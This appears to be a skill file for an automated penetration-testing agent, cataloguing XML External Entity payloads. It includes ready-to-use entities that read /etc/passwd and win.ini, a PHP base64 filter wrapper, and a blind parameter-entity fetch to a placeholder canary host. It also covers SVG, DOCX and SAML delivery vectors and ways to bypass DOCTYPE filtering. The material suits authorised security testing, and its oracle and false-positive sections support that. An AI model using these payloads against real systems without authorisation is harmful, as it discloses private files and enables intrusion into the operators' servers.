---
name: xxe-payloads
description: Concrete XXE payloads - classic file read, parameter entities, blind OAST, SVG/DOCX vectors - anchored to the xxe oracle
---

# XML External Entity — Payload Arsenal

Confirm with the `xxe` oracle: it injects an external entity that resolves to a known local file and
confirms only when that file's own content comes back (and a canary for a non-existent file does not).
Anywhere XML is parsed is in scope — not just obvious `.xml` bodies.

## Key Vulnerabilities

### Classic in-band file read
```
<?xml version="1.0"?>
<!DOCTYPE r [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<root>&xxe;</root>
```
- Replace `root`/the entity reference with an element the response actually echoes back.
- Windows target: `file:///c:/windows/win.ini` ; Java: `file:///etc/passwd` or a classpath resource.

### PHP wrapper (base64, for binary/That-which-breaks-XML files)
- `<!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd">` then decode the result.

### Parameter entities / blind (no direct echo)
```
<!DOCTYPE r [
 <!ENTITY % p SYSTEM "http://CANARY-HOST/x">
 %p; ]>
```
- Use an OAST/canary host you can observe; blind XXE proves out via the outbound fetch, like SSRF.

### Non-obvious vectors (XML hiding in another format)
- SVG upload: an `<svg>` with a DOCTYPE + entity, when the server rasterises/parses it
- DOCX/XLSX/ODT: the zipped `word/document.xml` etc. parsed on import
- SOAP / XML-RPC endpoints, SAML assertions, RSS/Atom ingestion

## Testing Methodology

1. Find every XML entry point, including the hidden ones (file upload that accepts SVG/DOCX, a SOAP/XML-RPC
   method, a SAML/`Content-Type: application/xml` body). Flip a JSON endpoint's content-type to XML and retry
   — many parsers accept both.
2. Send the classic file-read entity through `run_oracle` → `xxe`; it confirms when the local file's content
   returns and the non-existent-file canary does not.
3. No echo? Switch to the parameter-entity/OAST form and confirm via the observed outbound fetch.
4. Blocked DOCTYPE? Try parameter entities, a different XML vector (SVG/DOCX), or UTF-16/UTF-7 encoding of the
   prolog — the weakness is the same parser accepting external entities.

## Validation

The `xxe` oracle confirms when an external entity resolving to a known local file returns that file's content (in-band), or for blind XXE when the parameter-entity fetch reaches an observed canary; a non-existent-file control must not.

## False Positives

- A parser that rejects the DOCTYPE (entities disabled) is NOT vulnerable — a parse error is the secure outcome, not a finding.
- An error echoing your entity NAME but not the file CONTENT is not confirmed file disclosure.
- An endpoint that accepts XML but never parsed your injected entity (returned it verbatim) is not XXE.
